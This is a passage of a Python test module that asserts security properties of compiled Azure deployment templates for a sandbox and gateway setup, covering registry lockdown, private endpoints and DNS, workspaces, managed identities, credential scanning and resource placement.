        passed = deployment["properties"]["parameters"]["infraSubnetId"]["value"]
        _check_subnet_wiring(main, passed, subnet, f"{name} environment")

        # The platform-managed infrastructure resource group: the PoC RG name + a per-environment suffix.
        assert p["infrastructureResourceGroup"] == "[parameters('infrastructureResourceGroupName')]"
        infra_rg = deployment["properties"]["parameters"]["infrastructureResourceGroupName"]["value"]
        assert infra_rg == infra_rg_expr, f"environment infrastructure resource group drifted: {name}: {infra_rg}"


def _app_environment(main: dict, app: dict, tpl: dict, deployment: dict | None) -> str:
    """The resolved name of the environment a container app is placed in: an environment declared
    in the app's own template, or one that main wires in from an environment module's id output."""
    env_id = (app.get("properties") or {}).get("environmentId") or (app.get("properties") or {}).get(
        "managedEnvironmentId") or ""
    for env in _resources(tpl):
        if env.get("type") == "Microsoft.App/managedEnvironments" and not env.get("existing") and env_id == (
                f"[resourceId('Microsoft.App/managedEnvironments', {_expr(env['name'])})]"):
            return _passed_literal(deployment, env["name"]) if deployment else env["name"]
    m = re.fullmatch(r"\[parameters\('(\w+)'\)\]", env_id)
    if m and deployment is not None:
        passed = deployment["properties"]["parameters"].get(m.group(1), {}).get("value", "")
        try:
            source, output = _module_output(main, passed)
        except AssertionError:
            source = None
        if source is not None:
            src_tpl = _nested(source)
            src_env = _one(src_tpl, "Microsoft.App/managedEnvironments")
            if src_tpl.get("outputs", {}).get(output, {}).get("value") == (
                    f"[resourceId('Microsoft.App/managedEnvironments', {_expr(src_env['name'])})]"):
                return _passed_literal(source, src_env["name"])
    raise AssertionError(f"cannot resolve the environment of app {app.get('name')}: {env_id!r}")


def _check_gateway_ingress(main: dict) -> None:
    """At most MAX_GATEWAY_INGRESS_APPS container app with ingress, and only in the gateway
    environment (WI#13 adds the gateway). Until the static-IP second pass the sandbox-to-gateway
    rules target the whole gateway subnet, so this is what keeps them gateway-only in the
    templates (apps created outside them are the Azure Policy residual)."""
    ingress: dict[str, list[str]] = {}
    for app, tpl, deployment in _tree_all(main, "Microsoft.App/containerApps"):
        if not ((app.get("properties") or {}).get("configuration") or {}).get("ingress"):
            continue
        ingress.setdefault(_app_environment(main, app, tpl, deployment), []).append(str(app.get("name")))
    outside = {env: apps for env, apps in ingress.items() if env != GATEWAY_ENV}
    assert not outside, f"app with ingress outside the gateway environment: {outside}"
    count = len(ingress.get(GATEWAY_ENV, []))
    assert count <= MAX_GATEWAY_INGRESS_APPS, (
        f"gateway environment hosts {count} apps with ingress (at most {MAX_GATEWAY_INGRESS_APPS}): {ingress[GATEWAY_ENV]}")


def _registries(main: dict) -> dict[str, tuple[dict, dict, dict]]:
    """{"gateway"|"sandbox": (registry, its template, its deployment)}: exactly the two registries,
    declared together, each told apart by the acr.bicep parameter holding its name (REGISTRIES),
    for which main passes the pinned name."""
    found = _tree_all(main, "Microsoft.ContainerRegistry/registries")
    assert len(found) == 2, f"expected 2 registries in the tree, got {len(found)}"
    assert found[0][1] is found[1][1], "the two registries must be declared together"
    out = {}
    for role, (param, passed_name, _, _) in REGISTRIES.items():
        match = [t for t in found if t[0]["name"] == f"[parameters('{param}')]"]
        assert len(match) == 1, f"{role} registry is not named by parameter {param}: {[t[0]['name'] for t in found]}"
        passed = match[0][2]["properties"]["parameters"].get(param, {}).get("value")
        assert passed == passed_name, f"{role} registry name drifted: {passed}"
        out[role] = match[0]
    return out


def _check_registry(main: dict) -> None:
    """Both registries: Premium SKU, public network access disabled, no trusted-service bypass,
    export policy disabled, admin user (the registry password) off, and exactly their pinned
    property set (no network rule set, other policies, ...). Anonymous pull is explicitly off on
    the gateway registry and on on the sandbox registry."""
    for role, (acr, _, _) in _registries(main).items():
        want = REGISTRIES[role][2]
        assert acr.get("sku") == EXPECTED_REGISTRY_SKU, f"{role} registry SKU drifted: {acr.get('sku')}"
        p = acr["properties"]
        assert p.get("adminUserEnabled") is False, f"{role} registry admin user is enabled: {p.get('adminUserEnabled')!r}"
        assert p.get("publicNetworkAccess") == "Disabled", (
            f"{role} registry public network access is not disabled: {p.get('publicNetworkAccess')!r}")
        assert p.get("networkRuleBypassOptions") == "None", (
            f"{role} registry trusted-service bypass is not None: {p.get('networkRuleBypassOptions')!r}")
        assert p.get("policies") == EXPECTED_EXPORT_POLICY, (
            f"{role} registry export policy is not disabled: {p.get('policies')}")
        if role == "gateway":
            assert p.get("anonymousPullEnabled") is False, (
                f"gateway registry anonymous pull is not off: {p.get('anonymousPullEnabled')!r}")
        else:
            assert p.get("anonymousPullEnabled") is True, (
                f"sandbox registry anonymous pull is not on: {p.get('anonymousPullEnabled')!r}")
        assert set(p) == set(want), f"{role} registry properties drifted: {sorted(p)}"
        assert p == want, f"{role} registry properties drifted: {p}"


def _check_private_link(main: dict) -> None:
    """Each registry's only path: exactly one private endpoint per registry, for exactly that
    registry (groupId `registry`), in the private-endpoint subnet (wired by name from the network
    module), on exactly its two pinned static IPs (the ones its NSG rules allow); one
    privatelink.azurecr.io zone, linked to exactly the PoC VNet without auto-registration; and
    each endpoint's DNS zone group writing into that zone. All are declared with the registries,
    so every reference is checked inside one template."""
    registries = _registries(main)
    _, tpl, deployment = registries["gateway"]
    passed = {k: v.get("value") for k, v in deployment["properties"]["parameters"].items()}

    pes = _tree_all(main, "Microsoft.Network/privateEndpoints")
    assert len(pes) == len(REGISTRIES), f"expected {len(REGISTRIES)} private endpoints in the tree, got {len(pes)}"
    groups = _tree_all(main, "Microsoft.Network/privateEndpoints/privateDnsZoneGroups")
    zones = [t for t in _tree_all(main, "Microsoft.Network/privateDnsZones") if t[0]["name"] == PRIVATE_DNS_ZONE]
    assert len(zones) == 1, f"expected one {PRIVATE_DNS_ZONE} zone in the tree, got {len(zones)}"
    zone, zone_tpl, _ = zones[0]
    assert zone_tpl is tpl, "private DNS zone and registries must be declared together"
    assert set(zone) <= {"type", "apiVersion", "name", "location", "tags"}, f"private DNS zone drifted: {sorted(zone)}"
    zone_id = f"[resourceId('Microsoft.Network/privateDnsZones', {_expr(zone['name'])})]"

    for role, (acr, _, _) in registries.items():
        param, _, _, (ip_var, data_ip_var) = REGISTRIES[role]
        pe_name = f"[format('pe-{{0}}', parameters('{param}'))]"
        match = [t for t in pes if t[0]["name"] == pe_name]
        assert len(match) == 1, f"{role} registry has no private endpoint named {pe_name}: {[t[0]['name'] for t in pes]}"
        pe, pe_tpl, _ = match[0]
        assert pe_tpl is tpl, f"{role} private endpoint and registries must be declared together"
        p = pe["properties"]
        assert set(p) == {"subnet", "privateLinkServiceConnections", "ipConfigurations"}, (
            f"{role} private endpoint properties drifted: {sorted(p)}")
        conns = p["privateLinkServiceConnections"]
        assert len(conns) == 1 and set(conns[0]) == {"name", "properties"} and set(conns[0]["properties"]) == {
            "privateLinkServiceId", "groupIds"}, f"{role} private endpoint connections drifted: {conns}"
        target = conns[0]["properties"]["privateLinkServiceId"]
        assert target == f"[resourceId('Microsoft.ContainerRegistry/registries', {_expr(acr['name'])})]", (
            f"{role} private endpoint does not target the registry: {target}")
        assert conns[0]["properties"]["groupIds"] == ["registry"], (
            f"{role} private endpoint groupIds drifted: {conns[0]['properties']['groupIds']}")
        assert p["subnet"] == {"id": "[parameters('privateEndpointSubnetId')]"}, (
            f"{role} private endpoint subnet drifted: {p['subnet']}")
        assert p["ipConfigurations"] == _pe_ip_configs(ip_var, data_ip_var), (
            f"{role} private endpoint IP configurations drifted: {p['ipConfigurations']}")

        # Its DNS zone group writes into exactly the one privatelink zone.
        group = [t for t in groups if t[0]["name"] == f"[format('{{0}}/{{1}}', {_expr(pe['name'])}, 'default')]"]
        assert len(group) == 1 and group[0][1] is tpl, f"{role} private endpoint has no DNS zone group with it"
        assert group[0][0]["properties"] == {"privateDnsZoneConfigs": [
            {"name": "privatelink-azurecr-io", "properties": {"privateDnsZoneId": zone_id}}]}, (
            f"{role} private DNS zone group drifted: {group[0][0]['properties']}")
    assert len(groups) == len(REGISTRIES), f"private DNS zone groups drifted: {[g[0]['name'] for g in groups]}"
    # Ordering: the sandbox endpoint is created after the gateway endpoint and its zone group
    # (same subnet, same zone), not in parallel.
    symbols = {id(r): k for k, r in tpl["resources"].items()} if isinstance(tpl["resources"], dict) else {}
    by_role = {role: next(t[0] for t in pes if t[0]["name"] == f"[format('pe-{{0}}', parameters('{REGISTRIES[role][0]}'))]")
               for role in REGISTRIES}
    gw_group = next(t[0] for t in groups if t[0]["name"] == f"[format('{{0}}/{{1}}', {_expr(by_role['gateway']['name'])}, 'default')]")
    want = {symbols.get(id(by_role["gateway"])), symbols.get(id(gw_group))}
    assert None not in want and want <= set(by_role["sandbox"].get("dependsOn", [])), (
        f"sandbox private endpoint is not ordered after the gateway endpoint and its zone group: "
        f"{by_role['sandbox'].get('dependsOn')}")
    _check_subnet_wiring(main, passed.get("privateEndpointSubnetId", ""), PE_SUBNET_NAME, "private endpoint")
    _check_endpoint_ips(main, deployment, "private endpoint")

    links = [t for t in _tree_all(main, "Microsoft.Network/privateDnsZones/virtualNetworkLinks") if t[1] is tpl]
    assert len(links) == 1, f"{PRIVATE_DNS_ZONE} zone has {len(links)} VNet links"
    link = links[0][0]
    assert link["name"] == f"[format('{{0}}/{{1}}', {_expr(zone['name'])}, 'vnet-link')]", (
        f"private DNS zone link is not on the privatelink zone: {link['name']}")
    assert link["properties"] == {"registrationEnabled": False, "virtualNetwork": {"id": "[parameters('vnetId')]"}}, (
        f"private DNS zone link drifted: {link['properties']}")
    _check_vnet_wiring(main, passed.get("vnetId", ""), "private DNS zone")


def _check_vnet_wiring(main: dict, passed: str, what: str) -> None:
    """`passed` (a module parameter value in main) is the network module's id output for exactly the one VNet."""
    vnet, vnet_tpl, network = _tree_one(main, "Microsoft.Network/virtualNetworks")
    try:
        source, output = _module_output(main, passed)
    except AssertionError:
        raise AssertionError(f"{what} is not linked to the PoC VNet: {passed}") from None
    got = vnet_tpl.get("outputs", {}).get(output, {}).get("value")
    assert source is network and got == f"[resourceId('Microsoft.Network/virtualNetworks', {_expr(vnet['name'])})]", (
        f"{what} is not linked to the PoC VNet: {output} = {got}")


def _env_module_output(main: dict, passed: str, prop: str, what: str) -> None:
    """`passed` is the gateway environment module's output that reads that environment's `prop`."""
    try:
        source, output = _module_output(main, passed)
    except AssertionError:
        raise AssertionError(f"{what} is not wired from an environment module: {passed}") from None
    src_tpl = _nested(source)
    envs = [r for r in _resources(src_tpl) if r.get("type") == "Microsoft.App/managedEnvironments"]
    name = _passed_literal(source, envs[0]["name"]) if len(envs) == 1 else None
    assert name == GATEWAY_ENV, f"{what} is not the gateway environment's: {source.get('name')} ({name})"
    symbols = [k for k, r in src_tpl["resources"].items() if r is envs[0]] if isinstance(src_tpl["resources"], dict) else []
    got = src_tpl.get("outputs", {}).get(output, {}).get("value")
    assert symbols and got == f"[reference('{symbols[0]}').{prop}]", f"{what} is not the environment's {prop}: {output} = {got}"


def _check_gateway_dns(main: dict) -> None:
    """The gateway environment's private DNS: exactly one zone besides privatelink.azurecr.io,
    named after the GATEWAY environment's default domain (wired from that environment module's
    output), holding exactly one record, a wildcard A record to the gateway environment's static
    IP, and one VNet link to the PoC VNet without auto-registration. Its module declares nothing else."""
    zones = [t for t in _tree_all(main, "Microsoft.Network/privateDnsZones") if t[0]["name"] != PRIVATE_DNS_ZONE]
    assert len(zones) == 1, f"expected one gateway DNS zone, got {[z[0]['name'] for z in zones]}"
    zone, tpl, deployment = zones[0]
    assert deployment is not None, "gateway DNS zone declared at subscription scope"
    types = sorted(r["type"] for r in _resources(tpl) if not r.get("existing"))
    assert types == GATEWAY_DNS_MODULE_TYPES, f"gateway DNS module drifted: {types}"
    assert set(zone) <= {"type", "apiVersion", "name", "location", "tags"}, f"gateway DNS zone drifted: {sorted(zone)}"
    m = re.fullmatch(r"\[parameters\('(\w+)'\)\]", zone["name"])
    assert m, f"gateway DNS zone name is not a parameter: {zone['name']}"
    params = {k: v.get("value") for k, v in deployment["properties"]["parameters"].items()}
    _env_module_output(main, params.get(m.group(1), ""), "defaultDomain", "gateway DNS zone name")

    (record,) = [r for r in _resources(tpl) if r["type"] == GATEWAY_DNS_TYPES["wildcard"]]
    assert record["name"] == f"[format('{{0}}/{{1}}', {_expr(zone['name'])}, '*')]", (
        f"gateway DNS record is not the zone's wildcard: {record['name']}")
    ip = (record.get("properties") or {}).get("aRecords") or [{}]
    shape = (set(record) <= {"type", "apiVersion", "name", "properties", "dependsOn"} and len(ip) == 1
             and set(record["properties"]) == {"ttl", "aRecords"} and record["properties"]["ttl"] == 3600
             and set(ip[0]) == {"ipv4Address"})
    assert shape, f"gateway DNS record drifted: {record.get('properties')}"
    m = re.fullmatch(r"\[parameters\('(\w+)'\)\]", ip[0]["ipv4Address"])
    assert m, f"gateway DNS record target is not a parameter: {ip[0]['ipv4Address']}"
    _env_module_output(main, params.get(m.group(1), ""), "staticIp", "gateway DNS record target")

    (link,) = [r for r in _resources(tpl) if r["type"] == GATEWAY_DNS_TYPES["vnetLink"]]
    assert link["name"] == f"[format('{{0}}/{{1}}', {_expr(zone['name'])}, 'vnet-link')]", (
        f"gateway DNS link is not on the zone: {link['name']}")
    assert link["properties"] == {"registrationEnabled": False, "virtualNetwork": {"id": "[parameters('vnetId')]"}}, (
        f"gateway DNS link drifted: {link['properties']}")
    _check_vnet_wiring(main, params.get("vnetId", ""), "gateway DNS zone")
    # Ordering: after the registries' module, whose privatelink zone links the same VNet.
    acr_symbol = next(k for k, r in main["resources"].items() if r is _registries(main)["gateway"][2])
    assert acr_symbol in deployment.get("dependsOn", []), (
        f"gateway DNS module is not ordered after the registries' module: {deployment.get('dependsOn')}")


WORKSPACE_PROPERTY_KEYS = {"sku", "retentionInDays", "workspaceCapping", "features"}


def _workspaces(main: dict) -> dict[str, tuple[dict, dict, dict]]:
    """{resolved workspace name: (workspace, its template, its deployment)}: exactly WORKSPACES."""
    found = {}
    for law, tpl, deployment in _tree_all(main, "Microsoft.OperationalInsights/workspaces"):
        assert deployment is not None, f"workspace declared at subscription scope: {law['name']}"
        name = _passed_literal(deployment, law["name"])
        assert name not in found, f"duplicate workspace name: {name}"
        found[name] = (law, tpl, deployment)
    assert set(found) == set(WORKSPACES), f"workspaces drifted: {sorted(found)}"
    return found


def _check_workspace(main: dict) -> None:
    """All three workspaces (WI#16): local (shared-key) auth off; pay-as-you-go SKU; no other
    property, so publicNetworkAccessForIngestion/Query stay unset (platform default); each in its
    own module with exactly the documented daily-cap alert on it, enabled."""
    for name, (law, law_tpl, logs) in _workspaces(main).items():
        _check_one_workspace(name, law, law_tpl, logs)


def _check_one_workspace(name: str, law: dict, law_tpl: dict, logs: dict) -> None:
    types = sorted(r["type"] for r in _resources(law_tpl))
    assert types == ["Microsoft.Insights/scheduledQueryRules", "Microsoft.OperationalInsights/workspaces"], (
        f"workspace module drifted: {name}: {types}")
    (alert,) = [r for r in _resources(law_tpl) if r["type"] == "Microsoft.Insights/scheduledQueryRules"]
    assert alert["name"] == "[format('alert-{0}-daily-cap', parameters('name'))]", f"cap alert name drifted: {alert['name']}"
    assert set(alert) <= {"type", "apiVersion", "name", "location", "tags", "properties", "dependsOn"}, (
        f"cap alert drifted: {name}: {sorted(alert)}")
    assert alert["properties"] == EXPECTED_CAP_ALERT_PROPERTIES, f"cap alert drifted: {name}: {alert['properties']}"
    p = law["properties"]
    assert p.get("features", {}).get("disableLocalAuth") is True, (
        f"workspace local auth is not disabled: features={p.get('features')}")
    assert p["features"] == {"disableLocalAuth": True}, f"workspace features drifted: {p['features']}"
    assert p.get("sku") == {"name": "PerGB2018"}, f"workspace SKU drifted: {p.get('sku')}"
    assert set(p) == WORKSPACE_PROPERTY_KEYS, f"workspace properties drifted: {sorted(p)}"
    # Log retention is audit evidence: the module parameter, at least 30 days, not overridden by main.
    retention = law_tpl["parameters"].get("retentionInDays", {})
    assert p["retentionInDays"] == "[parameters('retentionInDays')]" and retention.get("defaultValue", 0) >= 30 \
        and retention.get("minValue", 0) >= 30 and "retentionInDays" not in logs["properties"]["parameters"], (
        f"workspace retention drifted: {p['retentionInDays']} {retention} "
        f"{logs['properties']['parameters'].get('retentionInDays')}")


def _check_identities(main: dict) -> None:
    """The only identities are the three user-assigned managed identities, declared together in
    one module that declares nothing else (no federated credential), carrying no properties.
    No resource carries an `identity` block (system-assigned or attached) except (WI#27) the push
    host VM, which carries exactly the push identity; and no ACA resource (environment, app, job)
    references a user-assigned identity inline, i.e. in its own compiled JSON (a registry
    `identity`, an identity block), so the push identity is attachable in neither ACA environment.
    AB#36 (R-LOW-4): the text scan sees only what the resource spells out; an identity reached
    through an expression (a parameter, a variable, a module output) is kept out of a Microsoft.App
    resource by the image check's expression-path allowlist (no identity path is pinned), not by
    this check. WI#13, which replaces the ACA part with the precise identity rule, must re-derive
    this claim for the expressions it pins."""
    for r, _, deployment in _tree(main):
        if "identity" not in r:
            continue
        assert r["type"] == "Microsoft.Compute/virtualMachines", (
            f"resource carries a managed identity block: {r.get('name')}: {r['identity']}")
        assert r["identity"] == EXPECTED_PUSH_HOST_IDENTITY, f"push host identity drifted: {r['identity']}"
        passed = (deployment or {}).get("properties", {}).get("parameters", {}).get("identityName", {}).get("value", "")
        name = _resolve_main_var(main, passed)
        assert name == PUSH_IDENTITY_NAME, f"push host carries identity {name!r}, not the push identity"
    for r, _, _ in _tree(main):
        if r.get("type", "").lower().startswith("microsoft.app/"):
            blob = json.dumps(r).lower()
            assert "userassignedidentities" not in blob and "microsoft.managedidentity" not in blob, (
                f"ACA resource references a managed identity: {r.get('name')}")
    created = [(r, tpl) for r, tpl, _ in _tree(main)
               if r["type"] == "Microsoft.ManagedIdentity/userAssignedIdentities" and not r.get("existing")]
    assert len({id(t) for _, t in created}) == 1, "identities declared in more than one module"
    others = sorted({r["type"] for r in _resources(created[0][1])} - {"Microsoft.ManagedIdentity/userAssignedIdentities"})
    assert not others, f"identities module declares more than identities: {others}"
    for r, _ in created:
        assert set(r) == {"type", "apiVersion", "name", "location", "tags"}, f"identity drifted: {r['name']}: {sorted(r)}"
    assert _created_identity_names(main) == IDENTITY_NAMES, f"identities drifted: {_created_identity_names(main)}"


def _json_keys(node):
    if isinstance(node, dict):
        for key, value in node.items():
            yield key
            yield from _json_keys(value)
    elif isinstance(node, list):
        for value in node:
            yield from _json_keys(value)


# WI#27: the push host's SSH public key, the one key-shaped value in the tree, by its exact
# names: main's parameter (no default), the push host module's parameter, and main passing one to
# the other. Its type must be a plain string (a secure type is flagged separately). Fix round 3
# (R-F6): each name is exempt in its own template only, {parameter: "main" or "push host"}: main's
# pushHostSshPublicKey, and sshPublicKey in the push host module (the template declaring the VM)
# and on that module's deployment. The same names anywhere else are credential-shaped.
SSH_KEY_PARAMS = {"pushHostSshPublicKey": "main", "sshPublicKey": "push host"}


def _push_host_templates(main: dict) -> list[dict]:
    """The templates declaring a VM (the push host module; _check_push_host pins exactly one)."""
    return [tpl for r, tpl, _ in _tree(main)
            if r.get("type") == "Microsoft.Compute/virtualMachines" and not r.get("existing")]


def _credential_scan_view(resource: dict, push_host_templates: list[dict] | tuple = ()) -> dict:
    """The resource as the credential scan sees it. A module deployment is seen without its inline
    template (_walk_templates scans that template on its own). The exceptions: a storage
    account's `allowSharedKeyAccess` (credential-shaped by name) when it is exactly False, i.e.
    shared-key access OFF (WI#16 flow-log storage); and (WI#27) the push host VM's
    `disablePasswordAuthentication` when exactly True and its `ssh.publicKeys` when exactly the
    one pinned entry (a public key from the module parameter); the push host module deployment's
    `sshPublicKey` parameter when it is exactly main's pushHostSshPublicKey (fix round 3, R-F6: on
    that deployment only, the one whose template is in `push_host_templates`). Anything else is
    flagged."""
    if _nested(resource) is not None:
        scanned = copy.deepcopy(resource)
        del scanned["properties"]["template"]
        params = scanned["properties"].get("parameters") or {}
        if (any(_nested(resource) is t for t in push_host_templates)
                and params.get("sshPublicKey") == {"value": "[parameters('pushHostSshPublicKey')]"}):
            del params["sshPublicKey"]
        return scanned
    props = resource.get("properties") or {}
    if resource.get("type") == "Microsoft.Compute/virtualMachines":
        linux = ((props.get("osProfile") or {}).get("linuxConfiguration") or {})
        scanned = copy.deepcopy(resource)
        slinux = scanned["properties"]["osProfile"]["linuxConfiguration"] if linux else {}
        if linux.get("disablePasswordAuthentication") is True:
            del slinux["disablePasswordAuthentication"]
        if linux.get("ssh") == {"publicKeys": PUSH_HOST_SSH_KEYS}:
            del slinux["ssh"]
        return scanned
    if resource.get("type") != "Microsoft.Storage/storageAccounts" or props.get("allowSharedKeyAccess") is not False:
        return resource
    scanned = copy.deepcopy(resource)
    del scanned["properties"]["allowSharedKeyAccess"]
    return scanned


def _check_credentials(main: dict) -> None:
    """No list*() key/secret call, secure parameter or output, credential-named output,
    credential-shaped key (property, parameter, variable or output name) or credential-shaped
    literal value anywhere in the tree."""
    blob = json.dumps(main)
    assert not re.search(r"\blist[A-Za-z]*\(", blob), "compiled template calls list*()"
    m = CREDENTIAL_VALUE.search(blob)
    assert not m, f"credential-shaped value: {m.group(0) if m else ''}"
    outputs = set(main.get("outputs", {}))
    assert outputs == EXPECTED_MAIN_OUTPUTS, (
        f"main outputs drifted: added {sorted(outputs - EXPECTED_MAIN_OUTPUTS)}, "
        f"removed {sorted(EXPECTED_MAIN_OUTPUTS - outputs)}")
    push_host_templates = _push_host_templates(main)
    for t in _walk_templates(main):
        where = "main" if t is main else "push host" if any(t is p for p in push_host_templates) else None
        for section in ("parameters", "outputs"):
            for name, decl in t.get(section, {}).items():
                assert decl.get("type", "").lower() not in ("securestring", "secureobject"), (
                    f"secure {section[:-1]}: {name}")
                assert not decl.get("metadata", {}).get("__bicep_secure"), f"secure {section[:-1]}: {name}"
        for name in t.get("outputs", {}):
            assert not SECRET_NAME.search(name), f"output {name!r} looks like a credential"
        for r in _resources(t):
            for key in _json_keys(_credential_scan_view(r, push_host_templates)):
                assert not CREDENTIAL_KEY.search(key), f"credential-shaped property: {key} on {r.get('name')}"
        for section in ("parameters", "variables", "outputs"):
            entries = t.get(section, {})
            if section == "parameters":
                exempt = {k for k, v in entries.items()
                          if where is not None and SSH_KEY_PARAMS.get(k) == where
                          and v == {"type": "string", **({"metadata": v["metadata"]} if "metadata" in v else {})}}
                # AB#36 (S-LOW-3): an exempt parameter is not key-scanned, so its metadata may hold
                # a description and nothing else.
                for k in sorted(exempt):
                    meta = entries[k].get("metadata", {})
                    assert isinstance(meta, dict) and set(meta) <= {"description"} and isinstance(
                        meta.get("description", ""), str), (
                        f"SSH key parameter {k} carries metadata besides a description: "
                        f"{sorted(set(meta) - {'description'}) if isinstance(meta, dict) else meta!r}")
                entries = {k: v for k, v in entries.items() if k not in exempt}
            for key in _json_keys(entries):
                assert not CREDENTIAL_KEY.search(key), f"credential-shaped {section[:-1]}: {key}"


# DEFERRED: AB#66 (S9, R7, R8)
def _check_case_folded_names(main: dict) -> None:
    """AB#36 (R-LOW-2, S-LOW-4): ARM matches template symbols, parameter names and resource names
    without regard to case, while this contract looks them up exactly (the image check follows
    variables, parameter declarations and passed parameters; every check finds modules and
    resources by their spelling). So, in every template of the tree, the parameter, variable,
    output and resource symbol names are each unique after case-folding, and so are the
    (type, name) pairs of the resources it declares (two spellings of one name are two entries to
    this contract and one to ARM, which deploys only one of them) and the parameter names each of
    its module deployments passes. Two entries equal after case-folding fail, rather than leave it
    to a compiler diagnostic or to which one ARM keeps.

    Fix round 2 (S1): every parameter name a module deployment passes is declared in its template
    with exactly that spelling, so no passed value binds, for ARM, to a parameter the contract
    reads as unpassed. Fix round 2 (S2): a deployment (module) name must be a literal (fails
    closed otherwise), and any other resource name may not call toUpper() or toLower() directly
    (fails closed). Fix round 3 (S10): the (type, name) pairs are unique after case-folding both
    as written (round 1's comparison, kept, so `[parameters('NSGNAME')]` beside
    `[parameters('nsgName')]`, one parameter to ARM, still fails) and as evaluated, where _arm_eval
    resolves a name (variables, the literal parameters a module is passed or main's literal
    defaults, format(), concat()).

    Residual (AB#66: S9, R7): a name _arm_eval cannot resolve is compared only as written, so a
    case clash it would show is not seen. That covers a name built through a user-defined function
    (`__bicep.*`), trim() or any function outside _arm_eval's set (toUpper() or toLower() one
    variable or one passed expression away included), a reference() output, guid() or copyIndex(),
    and a parameter whose passed value is not a literal (a `[variables(...)]` or `[parameters(...)]`
    in the passing template, which _literal_params drops). Names are compared within one template
    at a time: two templates deploying one (type, name) to the same resource group are not
    compared at all."""
    labels = {id(main): "main"} | {id(_nested(r)): str(r.get("name")) for r, _, _ in _tree(main) if _nested(r) is not None}
    holders = {id(_nested(r)): r for r, _, _ in _tree(main) if _nested(r) is not None}

    def unique(names, where: str) -> None:
        seen: dict = {}
        for n in names:
            key = tuple(str(x).casefold() for x in n) if isinstance(n, tuple) else str(n).casefold()
            assert key not in seen, f"{seen[key]!r} and {n!r} are equal after case-folding in {where}"
            seen[key] = n

    def resource_name(r: dict, t: dict, params: dict, where: str):
        name, body = r.get("name"), _arm_expression(r.get("name"))
        if str(r.get("type", "")).casefold() == "microsoft.resources/deployments":
            assert isinstance(name, str) and body is None, (
                f"deployment name in {where} is not a literal (fails closed): {name!r}")
            return name
        if body is None:
            return name
        assert not {"toupper", "tolower"} & set(_arm_functions(body)), (
            f"resource name in {where} changes case (fails closed): {name}")
        try:
            return _arm_eval(name, t.get("variables") or {}, params)
        except AssertionError:
            return name

    for t in _walk_templates(main):
        where = labels[id(t)]
        for section in ("parameters", "variables", "outputs", "resources"):
            entries = t.get(section) or {}
            if isinstance(entries, dict):
                unique(entries, f"the {section} of {where}")
        params = _literal_params(t, holders.get(id(t)))
        declared = [r for r in _resources(t) if not r.get("existing")]
        evaluated = [(r.get("type"), resource_name(r, t, params, where)) for r in declared]
        unique([(r.get("type"), r.get("name")) for r in declared], f"the resources {where} declares, as written")
        unique(evaluated, f"the resources {where} declares, as evaluated")
        for r in _resources(t):
            nested = _nested(r)
            if nested is not None:
                passed = (r.get("properties") or {}).get("parameters") or {}
                unique(passed, f"the parameters {r.get('name')} is passed")
                undeclared = sorted(set(passed) - set(nested.get("parameters") or {}))
                assert not undeclared, (
                    f"{r.get('name')} is passed {undeclared}, not declared with that exact spelling in its template")


def _check_placement(main: dict) -> None:
    """Data residency on the deployed tree: the one resource group, every module deployed into
    it and nowhere else, no deeper nesting, and every located resource in the PoC region taken
    from the single-sourced constants. The one exception (WI#16): the flow-log module goes to the
    subscription's existing Network Watcher resource group, and declares only the flow log (a
    child of that Network Watcher, in the PoC region)."""
    location = _const("location")
    assert main.get("variables", {}).get("resourceGroupName") == _const("resourceGroupName"), (
        f"resource group drifted: {main.get('variables', {}).get('resourceGroupName')}")
    watcher_rg = main.get("variables", {}).get("networkWatcherResourceGroupName")
    assert watcher_rg == _const("networkWatcherResourceGroupName") == "NetworkWatcherRG", (
        f"Network Watcher resource group drifted: {watcher_rg}")
    for r in _resources(main):
        if r["type"] == "Microsoft.Resources/deployments" and r.get("resourceGroup") == (
                "[variables('networkWatcherResourceGroupName')]"):
            declared = sorted(x["type"] for x in _resources(_nested(r)) if not x.get("existing"))
            existing = sorted(x["type"] for x in _resources(_nested(r)) if x.get("existing"))
            assert declared == ["Microsoft.Network/networkWatchers/flowLogs"] and existing == [
                "Microsoft.Network/networkWatchers"], (
                f"module deployed outside the PoC resource group: {r['name']} -> NetworkWatcherRG declares {declared}")
        elif r["type"] == "Microsoft.Resources/deployments":
            assert r.get("resourceGroup") == "[variables('resourceGroupName')]", (
                f"module deployed outside the PoC resource group: {r['name']} -> {r.get('resourceGroup')}")
        else:
            assert r["type"] == "Microsoft.Resources/resourceGroups", f"subscription-scope resource: {r['type']}"
            assert r["name"] == "[variables('resourceGroupName')]", f"resource group drifted: {r['name']}"
    for r, _, deployment in _tree(main):
        if deployment is not None:
            assert r["type"] != "Microsoft.Resources/deployments", f"nested deployment {r['name']}"
    flow_log_modules = [r["name"] for r in _resources(main) if r["type"] == "Microsoft.Resources/deployments"
                        and any(x["type"] == "Microsoft.Network/networkWatchers/flowLogs" for x in _resources(_nested(r)))]
    for name in flow_log_modules:
        dep = next(r for r in _resources(main) if r["name"] == name)
        assert dep.get("resourceGroup") == "[variables('networkWatcherResourceGroupName')]", (
            f"flow-log module is not in the Network Watcher resource group: {name} -> {dep.get('resourceGroup')}")
    # Exactly the GLOBAL_LOCATION_TYPES (private DNS zones and their VNet links) must be
    # 'global', from constants.bicep's globalLocation; every other located resource must be in
    # the PoC region. The exception is by exact type: no other resource may borrow 'global'.
    for t in _walk_templates(main):
        for r in _resources(t):
            if "location" not in r:
                continue
            if r["type"] in GLOBAL_LOCATION_TYPES:
                declared = t.get("variables", {}).get("globalLocation")
                assert r["location"] == "[variables('globalLocation')]" and declared == _const("globalLocation") \
                    == "global", f"resource placed outside global: {r.get('name')} location={r['location']} ({declared})"
                continue
            declared = t.get("variables", {}).get("location")
            assert r["location"] == "[variables('location')]" and declared == location, (
                f"resource placed outside {location}: {r.get('name')} location={r['location']} ({declared})")


EXPECTED_LOG_CATEGORIES = ("ContainerAppConsoleLogs", "ContainerAppSystemLogs")
# Every diagnostic setting, by the resource it is on: (type, resolved name) -> (workspace, its exact
# log categories, logAnalyticsDestinationType or None). The firewall log and the DNS policy log
# (both as resource-specific "Dedicated" tables; DnsResponse's only documented table is
# DNSQueryLogs) go to the evidence workspace, the sandbox environment's logs to their own
# (WI#16): task code controls its stdout and must blind neither the evidence nor the gateway.
FIREWALL_LOG_CATEGORIES = ("AZFWApplicationRule", "AZFWNetworkRule", "AZFWThreatIntel")
DNS_LOG_CATEGORIES = ("DnsResponse",)
DIAG_TARGETS = {
    ("Microsoft.App/managedEnvironments", GATEWAY_ENV): (GATEWAY_WORKSPACE, EXPECTED_LOG_CATEGORIES, None),
